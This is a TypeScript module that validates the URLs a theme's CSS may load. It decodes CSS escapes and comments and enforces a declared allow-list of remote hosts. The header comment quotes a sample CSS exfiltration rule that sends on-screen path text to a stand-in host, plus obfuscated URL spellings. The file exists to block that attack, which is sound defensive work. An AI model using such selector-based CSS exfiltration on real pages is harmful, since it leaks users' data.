// What a theme's CSS may load from the web. Its CSS and tokens load its own files (in its
// folder, "./"), inline data, and the app's own files; anything on another host only if
// the theme lists that host in "remote", which Appearance shows (decision D2 in
// docs/design/skins-3.1.0.md). Without this a theme's CSS could send what's on screen to a
// server: `[title^="/home/a"] { background: url(https://x.test/?a) }`.
//
// The URLs are found the way the browser reads CSS: comments, strings and escapes
// (`u\72l(`, `\75 rl(`) are undone first, and each URL is resolved with the URL parser, so a
// host can't be reached by spelling the URL oddly (`//x.test`, `https:\\x.test`, `HTTPS://X.TEST`).

/** A "remote" entry: a host ("fonts.gstatic.com"), "*.host" for its subdomains too, or an origin ("https://cdn.test"). */
export interface RemoteHosts {
  exact: Set<string>
  /** "example.com" for "*.example.com": the host and anything under it. */
  under: string[]
}

const HOST = /^(?:\*\.)?(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)*[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?(?::\d{1,5})?$/

/** Read a theme's "remote" list. Entries that aren't hosts are reported, not used. */
export function readRemote(raw: unknown): { hosts: RemoteHosts; list: string[]; problems: string[] } {
  const hosts: RemoteHosts = { exact: new Set(), under: [] }
  const list: string[] = []
  const problems: string[] = []
  if (raw === undefined || raw === null) return { hosts, list, problems }
  if (!Array.isArray(raw)) return { hosts, list, problems: ['"remote" should be a list of hosts, such as ["fonts.gstatic.com"]'] }
  for (const entry of raw) {
    let host = typeof entry === 'string' ? entry.trim().toLowerCase() : ''
    // An origin is fine too: keep its host.
    if (/^https?:\/\//.test(host)) {
      try {
        host = new URL(host).host
      } catch {
        host = ''
      }
    }
    if (!host || !HOST.test(host)) {
      problems.push(`"remote": ${JSON.stringify(entry)} isn't a host (write it as "fonts.gstatic.com" or "*.example.com")`)
      continue
    }
    if (host.startsWith('*.')) hosts.under.push(host.slice(2))
    else hosts.exact.add(host)
    if (!list.includes(host)) list.push(host)
  }
  return { hosts, list, problems }
}

const isHex = (c: string) => /^[0-9a-f]$/i.test(c)
const isNameChar = (c: string) => /^[a-z0-9_-]$/i.test(c) || c.charCodeAt(0) >= 0x80

/** Functions whose string arguments are URLs too, as url()'s are. */
const URL_STRING_FUNCTIONS = new Set(['src', 'image-set', '-webkit-image-set', 'image'])

/**
 * Every URL a stylesheet would load: url(…), src("…"), image-set("…"), @import "…". Escapes
 * are decoded and comments skipped, as the browser does.
 */
export function cssUrls(css: string): string[] {
  const s = String(css)
  const out: string[] = []
  let i = 0

  /** A backslash escape at s[i] (the backslash): the character it stands for. Moves i past it. */
  function escape(): string {
    i++
    if (i >= s.length) return '�'
    if (isHex(s[i]!)) {
      let hex = ''
      while (hex.length < 6 && i < s.length && isHex(s[i]!)) hex += s[i++]
      // One whitespace after a hex escape belongs to it.
      if (i < s.length && /\s/.test(s[i]!)) i++
      const code = parseInt(hex, 16)
      return code === 0 || code > 0x10ffff || (code >= 0xd800 && code <= 0xdfff) ? '�' : String.fromCodePoint(code)
    }
    return s[i++]!
  }

  function string(quote: string): string {
    i++
    let text = ''
    while (i < s.length && s[i] !== quote) {
      if (s[i] === '\n') break
      if (s[i] === '\\') {
        // A backslash before a newline continues the string.
        if (s[i + 1] === '\n') {
          i += 2
          continue
        }
        text += escape()
      } else text += s[i++]
    }
    i++
    return text
  }

  function name(): string {
    let text = ''
    while (i < s.length) {
      if (s[i] === '\\' && s[i + 1] !== '\n') text += escape()
      else if (isNameChar(s[i]!)) text += s[i++]
      else break
    }
    return text
  }

  function skipSpaceAndComments() {
    for (;;) {
      while (i < s.length && /\s/.test(s[i]!)) i++
      if (s.startsWith('/*', i)) {
        const end = s.indexOf('*/', i + 2)
        i = end < 0 ? s.length : end + 2
      } else return
    }
  }

  /** After `url(`: the URL, quoted or not. */
  function urlBody(): string {
    while (i < s.length && /\s/.test(s[i]!)) i++
    if (s[i] === '"' || s[i] === "'") {
      const text = string(s[i]!)
      return text
    }
    let text = ''
    while (i < s.length && s[i] !== ')') {
      if (s[i] === '\\') text += escape()
      else text += s[i++]
    }
    return text.trim()
  }

  /** Inside a function whose strings are URLs: collect them until its closing parenthesis. */
  function urlStrings() {
    let depth = 1
    while (i < s.length && depth > 0) {
      skipSpaceAndComments()
      const c = s[i]
      if (c === undefined) return
      if (c === '"' || c === "'") out.push(string(c))
      else if (c === '(') {
        depth++
        i++
      } else if (c === ')') {
        depth--
        i++
      } else if (c === '\\' || isNameChar(c)) {
        const fn = name().toLowerCase()
        if (s[i] === '(') {
          i++
          if (fn === 'url') out.push(urlBody())
          else depth++
        }
      } else i++
    }
  }

  while (i < s.length) {
    const c = s[i]!
    if (s.startsWith('/*', i)) {
      const end = s.indexOf('*/', i + 2)
      i = end < 0 ? s.length : end + 2
    } else if (c === '"' || c === "'") string(c)
    else if (c === '@') {
      i++
      const rule = name().toLowerCase()
      if (rule === 'import') {
        skipSpaceAndComments()
        if (s[i] === '"' || s[i] === "'") out.push(string(s[i]!))
      } else if (rule === 'namespace') {
        // `@namespace svg url(http://www.w3.org/2000/svg)` names a namespace; nothing is loaded.
        while (i < s.length && s[i] !== ';') {
          if (s[i] === '"' || s[i] === "'") string(s[i]!)
          else i++
        }
      }
    } else if (c === '\\' || isNameChar(c)) {
      const fn = name().toLowerCase()
      if (!fn) {
        i++
        continue
      }
      if (s[i] !== '(') continue
      i++
      if (fn === 'url') out.push(urlBody())
      else if (URL_STRING_FUNCTIONS.has(fn)) urlStrings()
    } else i++
  }
  return out
}

/** Stand-in for the app's own address: what a relative URL resolves against. */
const APP = 'https://tinkr.app.invalid/theme/'

/** Why `url` may not be loaded, or null if it may. */
export function remoteProblem(url: string, hosts: RemoteHosts): string | null {
  const text = url.trim()
  // Its own files, a fragment (an SVG filter), and inline data load nothing from elsewhere.
  if (!text || text.startsWith('#') || text.startsWith('./')) return null
  let parsed: URL
  try {
    parsed = new URL(text, APP)
  } catch {
    return `${JSON.stringify(text)} isn't a URL this theme can load`
  }
  if (parsed.protocol === 'data:') return null
  if (parsed.protocol !== 'https:' && parsed.protocol !== 'http:') return `${JSON.stringify(text)}: a theme loads only its own files, inline data, and hosts it lists in "remote"`
  // Relative to the app: one of Tinkr's own files.
  if (parsed.host === new URL(APP).host) return null
  const host = parsed.host.toLowerCase()
  const hostname = parsed.hostname.toLowerCase()
  if (hosts.exact.has(host) || hosts.exact.has(hostname)) return null
  if (hosts.under.some((h) => hostname === h || hostname.endsWith(`.${h}`))) return null
  return `${JSON.stringify(text)}: add "${hostname}" to the theme's "remote" list to load files from it`
}

/** The first URL in `css` the theme may not load, as a problem; null when every one is allowed. */
export function cssRemoteProblem(css: string, hosts: RemoteHosts): string | null {
  for (const url of cssUrls(css)) {
    const problem = remoteProblem(url, hosts)
    if (problem) return problem
  }
  return null
}
